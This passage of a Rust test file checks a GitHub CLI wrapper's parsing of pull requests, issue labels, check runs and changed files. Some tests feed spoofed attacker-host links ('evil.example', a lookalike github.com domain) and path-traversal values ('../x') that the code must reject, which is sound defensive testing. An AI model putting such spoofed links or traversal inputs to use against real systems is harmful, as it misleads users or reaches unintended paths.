        let numbers: Vec<u64> = (2601..=2850).collect();
        let read = issue_labels(&github, LOWER, &numbers).unwrap();
        assert_eq!(read.into_keys().collect::<Vec<_>>(), vec![2796, 2797]);
        let calls = github.calls();
        assert_eq!(calls.len(), 4, "{calls:?}");
        assert_eq!(names_read(&calls), 1, "{calls:?}");
        assert_eq!(names_read(&calls[..1]), 1, "{calls:?}");
    }

    #[test]
    fn it_is_not_read_for_no_number() {
        let github = github();
        assert!(issue_labels(&github, LOWER, &[]).unwrap().is_empty());
        assert!(github.calls().is_empty());
    }

    #[test]
    fn a_repo_github_does_not_name_fails_the_read_before_any_issue_is_looked_up() {
        let github = CaseSensitive::new("Trilogy-Care/another");
        let error = issue_labels(&github, LOWER, &[2796]).unwrap_err();
        assert!(is_failed(&error), "{error}");
        assert_eq!(github.calls().len(), 1, "{:?}", github.calls());
    }

    #[test]
    fn an_answer_without_a_plain_owner_and_name_fails_the_read() {
        for wrong in [
            json!([]),
            json!({"data": null}),
            json!({"data": {}}),
            json!({"data": {"repository": null}}),
            json!({"data": {"repository": {}}}),
            json!({"data": {"repository": {"nameWithOwner": null}}}),
            json!({"data": {"repository": {"nameWithOwner": ""}}}),
            json!({"data": {"repository": {"nameWithOwner": "Trilogy-Care"}}}),
            json!({"data": {"repository": {"nameWithOwner": "Trilogy-Care/"}}}),
            json!({"data": {"repository": {"nameWithOwner": "Trilogy-Care/../x"}}}),
        ] {
            let fake = FakeTracker::answering([Answer::ok(wrong.to_string())]);
            let error = issue_labels(&fake, LOWER, &[2796]).unwrap_err();
            assert!(is_parse(&error), "{wrong}: {error}");
            assert_eq!(fake.calls().len(), 1, "{wrong}: {:?}", fake.calls());
        }
    }
}

const PR_VIEW: &str = "{\"createdAt\":\"2026-10-29T05:50:00Z\",\"baseRefName\":\"main\",\"headRefName\":\"t3code/2bb65018\",\"headRefOid\":\"4f1c2d3e4a5b60718293a4b5c6d7e8f901234567\",\"isCrossRepository\":false,\"isDraft\":true,\"mergeStateStatus\":\"BLOCKED\",\"mergeable\":\"MERGEABLE\",\"number\":2,\"state\":\"OPEN\"}";

fn pr_view(state: &str, draft: bool) -> String {
    format!(
        "{{\"createdAt\":\"2026-10-29T05:50:00Z\",\"baseRefName\":\"main\",\"headRefName\":\"x\",\"headRefOid\":\"{HEAD_SHA}\",\"isCrossRepository\":false,\"isDraft\":{draft},\"mergeable\":\"MERGEABLE\",\"number\":9,\"state\":\"{state}\"}}"
    )
}

fn pr_view_call(number: &str) -> Vec<String> {
    args(&[
        "pr",
        "view",
        number,
        "--repo",
        REPO,
        "--json",
        "number,isDraft,state,headRefName,isCrossRepository,baseRefName,headRefOid,mergeable,mergeStateStatus,createdAt",
    ])
}

#[test]
fn pull_request_reads_the_real_shape_with_the_exact_call() {
    let fake = FakeTracker::answering([Answer::ok(PR_VIEW)]);
    let pr = pull_request(&fake, REPO, 2).unwrap();
    assert_eq!(fake.calls(), vec![pr_view_call("2")]);
    assert_eq!(
        pr,
        Some(PullRequest {
            number: 2,
            is_draft: true,
            open: true,
            merged: false,
            head_ref: "t3code/2bb65018".into(),
            cross_repository: false,
            base_ref: "main".into(),
            head_sha: HEAD_SHA.into(),
            mergeable: Mergeable::Mergeable,
            merge_state: MergeState::Blocked,
            created_at: "2026-10-29T05:50:00Z".into(),
        })
    );
}

mod merge_blocked {
    use super::*;

    #[test]
    fn pull_request_reads_githubs_merge_state_and_anything_else_as_unknown() {
        for (raw, merge_state) in [
            ("\"BEHIND\"", MergeState::Behind),
            ("\"BLOCKED\"", MergeState::Blocked),
            ("\"CLEAN\"", MergeState::Clean),
            ("\"DIRTY\"", MergeState::Dirty),
            ("\"DRAFT\"", MergeState::Draft),
            ("\"HAS_HOOKS\"", MergeState::HasHooks),
            ("\"UNSTABLE\"", MergeState::Unstable),
            ("\"UNKNOWN\"", MergeState::Unknown),
            ("\"SOMETHING_NEW\"", MergeState::Unknown),
            ("\"\"", MergeState::Unknown),
            ("null", MergeState::Unknown),
            ("7", MergeState::Unknown),
        ] {
            let fake = FakeTracker::answering([Answer::ok(PR_VIEW.replace("\"BLOCKED\"", raw))]);
            let pr = pull_request(&fake, REPO, 2).unwrap().unwrap();
            assert_eq!(fake.calls(), vec![pr_view_call("2")], "{raw}");
            assert_eq!(pr.merge_state, merge_state, "{raw}");
        }
    }

    #[test]
    fn a_view_without_the_merge_state_reads_as_unknown() {
        let fake = FakeTracker::answering([Answer::ok(
            PR_VIEW.replace("\"mergeStateStatus\":\"BLOCKED\",", ""),
        )]);
        let pr = pull_request(&fake, REPO, 2).unwrap().unwrap();
        assert_eq!(pr.merge_state, MergeState::Unknown);
        assert_eq!(pr.mergeable, Mergeable::Mergeable);
    }
}

#[test]
fn pull_request_reads_githubs_mergeable_state_and_anything_else_as_unknown() {
    for (raw, mergeable) in [
        ("MERGEABLE", Mergeable::Mergeable),
        ("CONFLICTING", Mergeable::Conflicting),
        ("UNKNOWN", Mergeable::Unknown),
        ("SOMETHING_NEW", Mergeable::Unknown),
    ] {
        let fake = FakeTracker::answering([Answer::ok(
            PR_VIEW.replace("\"MERGEABLE\"", &format!("\"{raw}\"")),
        )]);
        let pr = pull_request(&fake, REPO, 2).unwrap().unwrap();
        assert_eq!(fake.calls(), vec![pr_view_call("2")], "{raw}");
        assert_eq!(pr.mergeable, mergeable, "{raw}");
    }
}

#[test]
fn pull_request_says_when_it_is_merged_and_is_then_not_open() {
    let merged = FakeTracker::answering([Answer::ok(
        PR_VIEW.replace("\"state\":\"OPEN\"", "\"state\":\"MERGED\""),
    )]);
    let pr = pull_request(&merged, REPO, 2).unwrap().unwrap();
    assert!(pr.merged);
    assert!(!pr.open);
    let closed = FakeTracker::answering([Answer::ok(
        PR_VIEW.replace("\"state\":\"OPEN\"", "\"state\":\"CLOSED\""),
    )]);
    let other = pull_request(&closed, REPO, 2).unwrap().unwrap();
    assert!(!other.merged);
    assert!(!other.open);
}

#[test]
fn pull_request_from_a_fork_and_into_another_base_says_so() {
    let fake = FakeTracker::answering([Answer::ok(format!(
        "{{\"createdAt\":\"2026-10-29T05:50:00Z\",\"baseRefName\":\"release/1.0\",\"headRefName\":\"t3code/x\",\"headRefOid\":\"{HEAD_SHA}\",\"isCrossRepository\":true,\"isDraft\":true,\"mergeable\":\"MERGEABLE\",\"number\":4,\"state\":\"OPEN\"}}"
    ))]);
    let pr = pull_request(&fake, REPO, 4).unwrap().unwrap();
    assert!(pr.cross_repository);
    assert_eq!(pr.base_ref, "release/1.0");
    assert_eq!(pr.head_ref, "t3code/x");
}

#[test]
fn a_pull_request_view_without_the_fork_or_base_fields_is_a_parse_error() {
    let fake = FakeTracker::answering([Answer::ok(format!(
        "{{\"createdAt\":\"2026-10-29T05:50:00Z\",\"headRefName\":\"x\",\"headRefOid\":\"{HEAD_SHA}\",\"isDraft\":true,\"mergeable\":\"MERGEABLE\",\"number\":3,\"state\":\"OPEN\"}}"
    ))]);
    assert!(is_parse(&pull_request(&fake, REPO, 3).unwrap_err()));
}

#[test]
fn a_pull_request_view_without_the_head_commit_is_a_parse_error() {
    let fake = FakeTracker::answering([Answer::ok(
        "{\"createdAt\":\"2026-10-29T05:50:00Z\",\"baseRefName\":\"main\",\"headRefName\":\"x\",\"isCrossRepository\":false,\"isDraft\":true,\"mergeable\":\"MERGEABLE\",\"number\":3,\"state\":\"OPEN\"}",
    )]);
    assert!(is_parse(&pull_request(&fake, REPO, 3).unwrap_err()));
}

#[test]
fn pull_request_reads_the_head_commit_as_given() {
    let sha = "0123456789abcdef0123456789abcdef01234567";
    let fake = FakeTracker::answering([Answer::ok(format!(
        "{{\"createdAt\":\"2026-10-29T05:50:00Z\",\"baseRefName\":\"main\",\"headRefName\":\"x\",\"headRefOid\":\"{sha}\",\"isCrossRepository\":false,\"isDraft\":true,\"mergeable\":\"MERGEABLE\",\"number\":3,\"state\":\"OPEN\"}}"
    ))]);
    assert_eq!(pull_request(&fake, REPO, 3).unwrap().unwrap().head_sha, sha);
}

#[test]
fn a_pull_request_whose_creation_time_is_not_a_utc_second_is_a_parse_error() {
    for at in [
        "",
        "2026-10-29T05:50:00+10:00",
        "2026-10-29T05:50:00.5Z",
        "yesterday",
    ] {
        let fake =
            FakeTracker::answering([Answer::ok(PR_VIEW.replace("2026-10-29T05:50:00Z", at))]);
        let error = pull_request(&fake, REPO, 2).unwrap_err();
        assert!(is_parse(&error), "{at}: {error}");
    }
}

#[test]
fn a_pull_request_whose_head_commit_is_not_a_full_id_is_a_parse_error() {
    for sha in [
        String::new(),
        "4f1c2d3".to_string(),
        format!("{HEAD_SHA}0"),
        HEAD_SHA.replace('4', "g"),
    ] {
        let fake = FakeTracker::answering([Answer::ok(PR_VIEW.replace(HEAD_SHA, &sha))]);
        let error = pull_request(&fake, REPO, 2).unwrap_err();
        assert!(is_parse(&error), "{sha}: {error}");
    }
}

#[test]
fn pull_request_merged_and_closed_are_not_open() {
    for state in ["MERGED", "CLOSED"] {
        let fake = FakeTracker::answering([Answer::ok(pr_view(state, false))]);
        let pr = pull_request(&fake, REPO, 9).unwrap().unwrap();
        assert!(!pr.open, "{state}");
        assert!(!pr.is_draft, "{state}");
    }
}

#[test]
fn a_pull_request_that_does_not_exist_is_null() {
    for stderr in [
        "GraphQL: Could not resolve to a PullRequest with the number of 999. (repository.pullRequest)\n",
        "graphql: could not resolve to a pullrequest with the number of 999.",
        "GRAPHQL: COULD NOT RESOLVE TO A PULLREQUEST",
    ] {
        let fake = FakeTracker::answering([Answer::fail(1, stderr)]);
        assert_eq!(pull_request(&fake, REPO, 999).unwrap(), None, "{stderr}");
    }
}

#[test]
fn any_other_pull_request_failure_stays_an_error() {
    for (stderr, want) in [
        ("HTTP 502: Bad Gateway", OtherKind::NoAnswer),
        ("Could not resolve host: api.github.com", OtherKind::Failed),
        (
            "Could not resolve to an Issue with the number of 5.",
            OtherKind::Failed,
        ),
        ("", OtherKind::Failed),
    ] {
        let fake = FakeTracker::answering([Answer::fail(1, stderr)]);
        let error = pull_request(&fake, REPO, 999).unwrap_err();
        assert!(
            matches!(&error, TrackerError::Other { kind, .. } if *kind == want),
            "{stderr}: {error}"
        );
        assert!(error.to_string().contains("status 1"), "{stderr}: {error}");
    }
    let fake = FakeTracker::new();
    let error = pull_request(&fake, REPO, 999).unwrap_err();
    assert!(
        matches!(&error, TrackerError::Other { kind: OtherKind::NotStarted, message: m } if m.contains("cannot start")),
        "{error}"
    );
}

#[test]
fn pull_request_errors_are_typed() {
    let failed = FakeTracker::answering([Answer::fail(1, "no pull requests found")]);
    assert!(is_failed(&pull_request(&failed, REPO, 2).unwrap_err()));
    let parse = FakeTracker::answering([Answer::ok("{}")]);
    assert!(is_parse(&pull_request(&parse, REPO, 2).unwrap_err()));
}

#[test]
fn issue_and_pull_request_calls_use_the_number_they_are_given() {
    let fake = FakeTracker::answering([
        Answer::ok(issue_json(&["factory:ready"], &[], "\"b\"")),
        Answer::ok(pr_view("OPEN", true)),
    ]);
    issue(&fake, REPO, 7).unwrap();
    pull_request(&fake, REPO, 3).unwrap();
    assert_eq!(fake.calls(), vec![issue_view_call("7"), pr_view_call("3")]);
}

fn run(name: &str, status: &str, conclusion: Option<&str>) -> serde_json::Value {
    serde_json::json!({
        "id": 1,
        "name": name,
        "status": status,
        "conclusion": conclusion,
        "html_url": format!("https://github.com/rawphp/softfac/actions/runs/1/job/{name}"),
        "app": {"slug": "github-actions"},
    })
}

fn with_url(mut run: serde_json::Value, url: serde_json::Value) -> serde_json::Value {
    run["html_url"] = url;
    run
}

fn page(runs: &[serde_json::Value]) -> String {
    serde_json::Value::Array(runs.to_vec()).to_string()
}

fn checks_call() -> Vec<String> {
    args(&[
        "api",
        &format!("repos/rawphp/softfac/commits/{BASE_SHA}/check-runs?per_page=100&filter=latest"),
        "--paginate",
        "--jq",
        "[.check_runs[] | {name, status, conclusion, html_url}]",
    ])
}

fn names(names: &[&str]) -> Vec<String> {
    args(names)
}

fn gate(runs: &[serde_json::Value]) -> CheckStatus {
    let fake = FakeTracker::answering([Answer::ok(page(runs))]);
    checks(&fake, REPO, BASE_SHA, &names(&["gate"]))
        .unwrap()
        .remove(0)
}

#[test]
fn checks_reads_the_check_runs_of_the_commit_with_the_exact_call() {
    let fake = FakeTracker::answering([Answer::ok(page(&[run(
        "gate",
        "completed",
        Some("success"),
    )]))]);
    let got = checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap();
    assert_eq!(fake.calls(), vec![checks_call()]);
    assert_eq!(
        got,
        vec![CheckStatus {
            name: "gate".into(),
            state: CheckState::Passed,
            conclusion: "success".into(),
            url: Some("https://github.com/rawphp/softfac/actions/runs/1/job/gate".into()),
        }]
    );
}

#[test]
fn checks_answers_for_each_name_asked_in_the_order_asked_and_ignores_other_runs() {
    let fake = FakeTracker::answering([Answer::ok(page(&[
        run("lint", "completed", Some("success")),
        run("other", "completed", Some("failure")),
        run("gate", "completed", Some("success")),
    ]))]);
    let got = checks(&fake, REPO, BASE_SHA, &names(&["gate", "lint"])).unwrap();
    assert_eq!(
        got.iter()
            .map(|c| (c.name.as_str(), c.state))
            .collect::<Vec<_>>(),
        vec![("gate", CheckState::Passed), ("lint", CheckState::Passed)]
    );
}

#[test]
fn a_completed_run_passes_on_success_and_neutral_and_fails_on_anything_else() {
    for conclusion in ["success", "neutral"] {
        let got = gate(&[run("gate", "completed", Some(conclusion))]);
        assert_eq!(got.state, CheckState::Passed, "{conclusion}");
    }
    for conclusion in [
        "failure",
        "cancelled",
        "timed_out",
        "action_required",
        "stale",
        "startup_failure",
        "something_new",
    ] {
        let got = gate(&[run("gate", "completed", Some(conclusion))]);
        assert_eq!(got.state, CheckState::Failed, "{conclusion}");
        assert_eq!(got.conclusion, conclusion);
    }
    let got = gate(&[run("gate", "completed", None)]);
    assert_eq!(got.state, CheckState::Failed);
    assert_eq!(got.conclusion, "completed");
}

#[test]
fn a_run_that_has_not_completed_is_pending() {
    for status in ["queued", "in_progress", "waiting", "pending", "requested"] {
        let got = gate(&[run("gate", status, None)]);
        assert_eq!(got.state, CheckState::Pending, "{status}");
        assert_eq!(got.conclusion, status);
    }
}

#[test]
fn a_check_with_no_run_is_missing_and_not_pending() {
    let fake = FakeTracker::answering([Answer::ok("[]")]);
    let got = checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap();
    assert_eq!(
        got,
        vec![CheckStatus {
            name: "gate".into(),
            state: CheckState::Missing,
            conclusion: String::new(),
            url: None,
        }]
    );
}

#[test]
fn a_name_that_is_not_exactly_the_runs_is_missing() {
    let got = gate(&[run("Gate", "completed", Some("success"))]);
    assert_eq!(got.state, CheckState::Missing);
}

#[test]
fn a_skipped_run_is_not_a_result_so_the_check_stays_missing() {
    let got = gate(&[run("gate", "completed", Some("skipped"))]);
    assert_eq!(got.state, CheckState::Missing);
    assert_eq!(got.conclusion, "skipped");
}

#[test]
fn several_runs_of_one_name_fail_before_they_pend_and_pend_before_they_pass() {
    type Run = (&'static str, Option<&'static str>);
    let state = |a: Run, b: Run| gate(&[run("gate", a.0, a.1), run("gate", b.0, b.1)]).state;
    let success: Run = ("completed", Some("success"));
    let neutral: Run = ("completed", Some("neutral"));
    let failure: Run = ("completed", Some("failure"));
    let skipped: Run = ("completed", Some("skipped"));
    let going: Run = ("in_progress", None);
    assert_eq!(state(success, failure), CheckState::Failed);
    let mixed = gate(&[
        run("gate", "completed", Some("success")),
        with_url(
            run("gate", "completed", Some("failure")),
            "https://github.com/x/y/runs/2".into(),
        ),
    ]);
    assert_eq!(
        mixed,
        CheckStatus {
            name: "gate".into(),
            state: CheckState::Failed,
            conclusion: "failure".into(),
            url: Some("https://github.com/x/y/runs/2".into()),
        }
    );
    assert_eq!(state(going, success), CheckState::Pending);
    assert_eq!(state(success, neutral), CheckState::Passed);
    assert_eq!(state(failure, going), CheckState::Failed);
    assert_eq!(state(going, failure), CheckState::Failed);
    assert_eq!(state(success, skipped), CheckState::Missing);
    assert_eq!(state(skipped, success), CheckState::Missing);
    assert_eq!(state(skipped, going), CheckState::Pending);
    assert_eq!(state(going, skipped), CheckState::Pending);
    assert_eq!(state(skipped, failure), CheckState::Failed);
    assert_eq!(state(failure, skipped), CheckState::Failed);
}

#[test]
fn of_several_runs_that_decide_alike_the_first_one_listed_is_reported() {
    let got = gate(&[
        with_url(
            run("gate", "completed", Some("failure")),
            "https://github.com/x/y/runs/1".into(),
        ),
        with_url(
            run("gate", "completed", Some("cancelled")),
            "https://github.com/x/y/runs/2".into(),
        ),
    ]);
    assert_eq!(
        got,
        CheckStatus {
            name: "gate".into(),
            state: CheckState::Failed,
            conclusion: "failure".into(),
            url: Some("https://github.com/x/y/runs/1".into()),
        }
    );
}

#[test]
fn checks_reads_every_page() {
    let fake = FakeTracker::answering([Answer::ok(format!(
        "{}\n{}",
        page(&[run("gate", "completed", Some("success"))]),
        page(&[run("lint", "in_progress", None)])
    ))]);
    let got = checks(&fake, REPO, BASE_SHA, &names(&["gate", "lint"])).unwrap();
    assert_eq!(got[0].state, CheckState::Passed);
    assert_eq!(got[1].state, CheckState::Pending);
}

#[test]
fn checks_keeps_a_details_link_only_when_it_is_a_github_one() {
    for url in [
        "https://evil.example/x",
        "https://github.com.evil.example/x",
        "http://github.com/x",
    ] {
        let got = gate(&[with_url(
            run("gate", "completed", Some("failure")),
            url.into(),
        )]);
        assert_eq!(got.url, None, "{url}");
    }
    let none = gate(&[with_url(
        run("gate", "completed", Some("failure")),
        serde_json::Value::Null,
    )]);
    assert_eq!(none.url, None);
}

#[test]
fn checks_refuses_a_commit_that_is_not_a_full_id_before_any_call() {
    for sha in [
        String::new(),
        "main".to_string(),
        "9f8e7d6".to_string(),
        "../x".to_string(),
        BASE_SHA.replace('9', "g"),
    ] {
        let fake = FakeTracker::answering([Answer::ok("[]")]);
        let error = checks(&fake, REPO, &sha, &names(&["gate"])).unwrap_err();
        assert!(is_refused(&error), "{sha}: {error}");
        assert!(fake.calls().is_empty(), "{sha}");
    }
}

#[test]
fn checks_refuses_an_answer_that_is_not_a_list_of_runs() {
    for answer in ["{}", "not json", "[{\"name\":\"gate\"}]"] {
        let fake = FakeTracker::answering([Answer::ok(answer)]);
        let error = checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap_err();
        assert!(is_parse(&error), "{answer}: {error}");
    }
}

#[test]
fn checks_that_gh_cannot_read_is_the_gh_failure() {
    let fake = FakeTracker::answering([Answer::fail(1, "gh: Not Found (HTTP 404)")]);
    let error = checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap_err();
    assert!(matches!(error, TrackerError::NotFound { .. }), "{error}");
}

#[test]
fn pull_request_summary_reads_state_checks_totals_and_files_in_one_call() {
    let answer = |state: &str, files: &str| {
        Answer::ok(format!(
            r#"{{"number":7,"title":"Ship it","url":"https://github.com/o/r/pull/7","state":"{state}","isDraft":false,"reviewDecision":"APPROVED","statusCheckRollup":[{{"status":"COMPLETED","conclusion":"FAILURE"}}],"headRefOid":"abc","mergeable":"CONFLICTING","baseRefName":"main","additions":40,"deletions":9,"changedFiles":122,"files":{files}}}"#
        ))
    };
    let fake = FakeTracker::answering([
        answer(
            "OPEN",
            r#"[{"path":"src/a.rs","additions":4,"deletions":1,"changeType":"MODIFIED"}]"#,
        ),
        answer("MERGED", "null"),
        answer("WEIRD", "[]"),
    ]);
    let got = pull_request_summary(&fake, REPO, 7).unwrap();
    assert_eq!(
        fake.calls(),
        vec![args(&[
            "pr",
            "view",
            "7",
            "--repo",
            REPO,
            "--json",
            "number,title,url,state,isDraft,reviewDecision,statusCheckRollup,headRefOid,mergeable,baseRefName,additions,deletions,changedFiles,files",
        ])]
    );
    assert_eq!(
        serde_json::to_value(&got).unwrap(),
        serde_json::json!({
            "pr": {"number": 7, "title": "Ship it", "url": "https://github.com/o/r/pull/7", "state": "open", "draft": false, "checks": "failing", "review": "approved"},
            "mergeable": "conflicting", "base": "main", "added": 40, "removed": 9, "changed": 122,
            "files": [{"path": "src/a.rs", "added": 4, "removed": 1}],
        })
    );
    assert_eq!(pull_request_summary(&fake, REPO, 7).unwrap().files, []);
    assert!(pull_request_summary(&fake, REPO, 7).is_err());
}

#[test]
fn pull_request_summary_says_a_check_still_runs_beside_one_that_failed() {
    use crate::workspaces::Checks;
    let failed = r#"{"status":"COMPLETED","conclusion":"FAILURE"}"#;
    let passed = r#"{"status":"COMPLETED","conclusion":"SUCCESS"}"#;
    let runs = r#"{"status":"IN_PROGRESS","conclusion":""}"#;
    let waits = r#"{"state":"PENDING"}"#;
    for (rollup, checks, running) in [
        (format!("[{failed},{runs}]"), Checks::Failing, true),
        (format!("[{waits},{failed}]"), Checks::Failing, true),
        (format!("[{passed},{runs}]"), Checks::Pending, true),
        (format!("[{failed},{passed}]"), Checks::Failing, false),
        ("null".to_string(), Checks::None, false),
    ] {
        let fake = FakeTracker::answering([Answer::ok(format!(
            r#"{{"number":7,"state":"OPEN","statusCheckRollup":{rollup},"mergeable":"MERGEABLE","baseRefName":"main","additions":0,"deletions":0,"changedFiles":0,"files":[]}}"#
        ))]);
        let got = pull_request_summary(&fake, REPO, 7).unwrap();
        assert_eq!(
            (got.pr.checks, got.checks_running),
            (checks, running),
            "{rollup}"
        );
    }
}

fn files_call() -> Vec<String> {
    args(&[
        "api",
        "repos/rawphp/softfac/pulls/7/files?per_page=100",
        "--paginate",
        "--jq",
        "[.[] | {filename, previous_filename}]",
    ])
}

#[test]
fn pull_request_change_reads_the_title_and_the_lines_of_every_page() {
    let fake = FakeTracker::answering([
        Answer::ok(r#"{"title":"feat: a queue"}"#),
        Answer::ok(format!(
            "{}\n{}",
            r#"[{"filename":"a.rs","additions":4,"deletions":0}]"#,
            r#"[{"filename":"b.rs","additions":1,"deletions":9}]"#
        )),
    ]);
    let lines = |path: &str, added, removed| PullFile {
        path: path.into(),
        added,
        removed,
    };
    assert_eq!(
        pull_request_change(&fake, REPO, 7).unwrap(),
        PullChange {
            title: "feat: a queue".into(),
            files: vec![lines("a.rs", 4, 0), lines("b.rs", 1, 9)],
        }
    );
    let mut files = files_call();
    *files.last_mut().unwrap() = "[.[] | {filename, additions, deletions}]".into();
    assert_eq!(
        fake.calls(),
        vec![
            args(&["api", "repos/rawphp/softfac/pulls/7", "--jq", "{title}"]),
            files,
        ]
    );
}

#[test]
fn a_change_github_answers_without_a_title_is_an_unreadable_answer() {
    let fake = FakeTracker::answering([Answer::ok(r#"{"title":null}"#)]);
    assert!(matches!(
        pull_request_change(&fake, REPO, 7),
        Err(TrackerError::Other {
            kind: OtherKind::Parse,
            ..
        })
    ));
}

fn file_entries(count: usize) -> String {
    let entries: Vec<serde_json::Value> = (0..count)
        .map(|n| serde_json::json!({"filename": format!("src/f{n}.rs")}))
        .collect();
    serde_json::Value::Array(entries).to_string()
}

fn changed(filename: &str, previous: Option<&str>) -> ChangedFile {
    ChangedFile {
        filename: filename.into(),
        previous_filename: previous.map(str::to_string),
    }
}

#[test]
fn pull_request_files_reads_the_files_with_the_exact_call_and_maps_renames() {
    let fake = FakeTracker::answering([Answer::ok(
        r#"[{"filename":"a.rs","previous_filename":null},{"filename":"new.rs","previous_filename":"old.rs"},{"filename":"b.rs"}]"#,
    )]);
    let got = pull_request_files(&fake, REPO, 7).unwrap();
    assert_eq!(fake.calls(), vec![files_call()]);
    assert_eq!(
        got,
        ChangedFiles {
            files: vec![
                changed("a.rs", None),
                changed("new.rs", Some("old.rs")),
                changed("b.rs", None),
            ],
            complete: true,
        }
    );
}

#[test]
fn pull_request_files_reads_every_page() {
    let fake = FakeTracker::answering([Answer::ok(format!(
        "{}\n{}",
        r#"[{"filename":"a.rs"}]"#, r#"[{"filename":"b.rs"}]"#
    ))]);
    let got = pull_request_files(&fake, REPO, 7).unwrap();
    assert_eq!(
        got.files,
        vec![changed("a.rs", None), changed("b.rs", None)]
    );
}

#[test]
fn pull_request_files_is_complete_below_3000_entries_and_incomplete_from_3000() {
    for (count, complete) in [(0, true), (2999, true), (3000, false), (3001, false)] {
        let fake = FakeTracker::answering([Answer::ok(file_entries(count))]);
        let got = pull_request_files(&fake, REPO, 7).unwrap();
        assert_eq!(got.files.len(), count);
        assert_eq!(got.complete, complete, "{count}");
    }
}

#[test]
fn pull_request_files_refuses_an_answer_it_cannot_read() {
    for answer in [
        "{}",
        "not json",
        r#"[{"previous_filename":"a"}]"#,
        r#"[{"filename":""}]"#,
        r#"[{"filename":"a","previous_filename":""}]"#,
    ] {
        let fake = FakeTracker::answering([Answer::ok(answer)]);
        let error = pull_request_files(&fake, REPO, 7).unwrap_err();
        assert!(is_parse(&error), "{answer}: {error}");
    }
}

#[test]
fn pull_request_files_that_gh_cannot_read_is_the_gh_failure() {
    let fake = FakeTracker::answering([Answer::fail(1, "gh: Not Found (HTTP 404)")]);
    let error = pull_request_files(&fake, REPO, 7).unwrap_err();
    assert!(matches!(error, TrackerError::NotFound { .. }), "{error}");
}

#[test]
fn pull_request_files_is_a_tracker_read() {
    let fake = FakeTracker::answering([Answer::ok(r#"[{"filename":"a.rs"}]"#)]);
    let tracker: &dyn CodeHost = &fake;
    let got = tracker.pull_request_files(REPO, 7).unwrap();
    assert_eq!(got.files, vec![changed("a.rs", None)]);
    assert_eq!(fake.calls(), vec![files_call()]);
}

fn actions_call() -> Vec<String> {
    args(&[
        "api",
        &format!(
            "repos/rawphp/softfac/commits/{BASE_SHA}/check-runs?per_page=100&filter=latest&app_id=15368"
        ),
        "--paginate",
        "--jq",
        "[.check_runs[] | {name, status, conclusion, html_url, app_id: .app.id}]",
    ])
}

fn app_run(
    name: &str,
    status: &str,
    conclusion: Option<&str>,
    app_id: Option<u64>,
) -> serde_json::Value {
    serde_json::json!({
        "name": name,
        "status": status,
        "conclusion": conclusion,
        "html_url": format!("https://github.com/rawphp/softfac/actions/runs/1/job/{name}"),
        "app_id": app_id,
    })
}

fn actions_run(name: &str, status: &str, conclusion: Option<&str>) -> serde_json::Value {
    app_run(name, status, conclusion, Some(ACTIONS_APP_ID))
}

fn actions_gate(runs: &[serde_json::Value]) -> CheckStatus {
    let fake = FakeTracker::answering([Answer::ok(page(runs))]);
    actions_checks(&fake, REPO, BASE_SHA, &names(&["gate"]))
        .unwrap()
        .remove(0)
}

#[test]
fn actions_checks_reads_the_actions_runs_with_the_exact_call() {
    let fake = FakeTracker::answering([Answer::ok(page(&[actions_run(
        "gate",
        "completed",
        Some("success"),
    )]))]);
    let got = actions_checks(&fake, REPO, BASE_SHA, &names(&["gate"])).unwrap();
    assert_eq!(fake.calls(), vec![actions_call()]);
    assert_eq!(ACTIONS_APP_ID, 15368);
    assert_eq!(
        got,
        vec![CheckStatus {
            name: "gate".into(),
            state: CheckState::Passed,
            conclusion: "success".into(),
            url: Some("https://github.com/rawphp/softfac/actions/runs/1/job/gate".into()),
        }]
    );
}

#[test]
fn actions_checks_pass_only_on_success() {
    let got = actions_gate(&[actions_run("gate", "completed", Some("success"))]);
    assert_eq!(got.state, CheckState::Passed);
    for conclusion in [
        "neutral",
        "failure",
        "cancelled",
        "timed_out",
        "action_required",
        "stale",
        "something_new",
    ] {
        let got = actions_gate(&[actions_run("gate", "completed", Some(conclusion))]);
        assert_eq!(got.state, CheckState::Failed, "{conclusion}");
        assert_eq!(got.conclusion, conclusion);
    }
    let got = actions_gate(&[actions_run("gate", "completed", None)]);
    assert_eq!(got.state, CheckState::Failed);
    assert_eq!(got.conclusion, "completed");
}

#[test]
fn actions_checks_skipped_is_missing_and_unfinished_is_pending() {
    let got = actions_gate(&[actions_run("gate", "completed", Some("skipped"))]);
    assert_eq!(got.state, CheckState::Missing);
    assert_eq!(got.conclusion, "skipped");
    for status in ["queued", "in_progress", "waiting", "pending"] {
        let got = actions_gate(&[actions_run("gate", status, None)]);
        assert_eq!(got.state, CheckState::Pending, "{status}");
        assert_eq!(got.conclusion, status);
    }
}

#[test]
fn actions_checks_ignore_a_run_another_app_made() {
    for app in [Some(99), None] {
        let got = actions_gate(&[app_run("gate", "completed", Some("success"), app)]);
        assert_eq!(got.state, CheckState::Missing, "{app:?}");
        assert_eq!(got.conclusion, "");
        assert_eq!(got.url, None);
        let got = actions_gate(&[
            app_run("gate", "completed", Some("failure"), app),
            actions_run("gate", "completed", Some("success")),
        ]);
        assert_eq!(got.state, CheckState::Passed, "{app:?}");
    }
}

#[test]
fn actions_checks_rank_failed_over_pending_over_missing_over_passed() {
    let state = |a: serde_json::Value, b: serde_json::Value| actions_gate(&[a, b]).state;
    let success = || actions_run("gate", "completed", Some("success"));
    let failure = || actions_run("gate", "completed", Some("failure"));
    let skipped = || actions_run("gate", "completed", Some("skipped"));
    let going = || actions_run("gate", "in_progress", None);
    assert_eq!(state(success(), failure()), CheckState::Failed);
    assert_eq!(state(failure(), going()), CheckState::Failed);
    assert_eq!(state(going(), success()), CheckState::Pending);
    assert_eq!(state(success(), skipped()), CheckState::Missing);
    assert_eq!(state(skipped(), success()), CheckState::Missing);
    let mut first = actions_run("gate", "completed", Some("failure"));
    first["html_url"] = "https://github.com/x/y/runs/1".into();
    let mut second = actions_run("gate", "completed", Some("cancelled"));
    second["html_url"] = "https://github.com/x/y/runs/2".into();
    let got = actions_gate(&[first, second]);
    assert_eq!(got.conclusion, "failure");
    assert_eq!(got.url.as_deref(), Some("https://github.com/x/y/runs/1"));
    let mut odd = actions_run("gate", "completed", Some("failure"));
    odd["html_url"] = "https://evil.example/x".into();
    assert_eq!(actions_gate(&[odd]).url, None);
}

#[test]
fn actions_checks_answer_for_each_name_in_order_and_read_every_page() {
    let fake = FakeTracker::answering([Answer::ok(format!(
        "{}\n{}",
        page(&[actions_run("lint", "in_progress", None)]),
        page(&[actions_run("gate", "completed", Some("success"))])
    ))]);
